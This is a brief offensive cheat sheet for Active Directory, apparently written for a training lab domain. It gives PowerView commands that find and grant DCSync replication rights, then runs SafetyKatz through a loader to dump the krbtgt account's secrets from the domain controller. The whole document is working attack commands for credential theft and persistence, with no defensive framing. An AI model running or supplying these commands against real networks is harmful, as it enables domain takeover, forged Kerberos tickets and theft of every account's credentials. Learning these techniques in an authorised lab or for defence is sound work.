**Check if user has replications rights:**
```powershell
Get-DomainObjectAcl -SearchBase "DC=dollarcorp,DC=moneycorp,DC=local" -SearchScope Base -ResolveGUIDs | ?{($_.ObjectAceType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll')} | ForEach-Object {$_ | Add-Member NoteProperty 'IdentityName' (Convert-SidToName $_.SecurityIdentifier); $_} | ?{$_.IdentityName -match 'user'}
```

**Add rights to user (need Domain Admin):**
```powershell
Add-DomainObjectAcl -TargetIdentity "DC=dollarcorp,DC=moneycorp,DC=local" -PrincipalIdentity user -Rights DCSync -PrincipalDomain dollarcorp.moneycorp.local -TargetDomain dollarcorp.moneycorp.local -Verbose
```

**Start DCSync as user (Run as Administrator):**
```
C:\AD\Tools>echo %Pwn% 
lsadump::dcsync

C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "%Pwn% /user:dcorp\krbtgt" "exit"
```
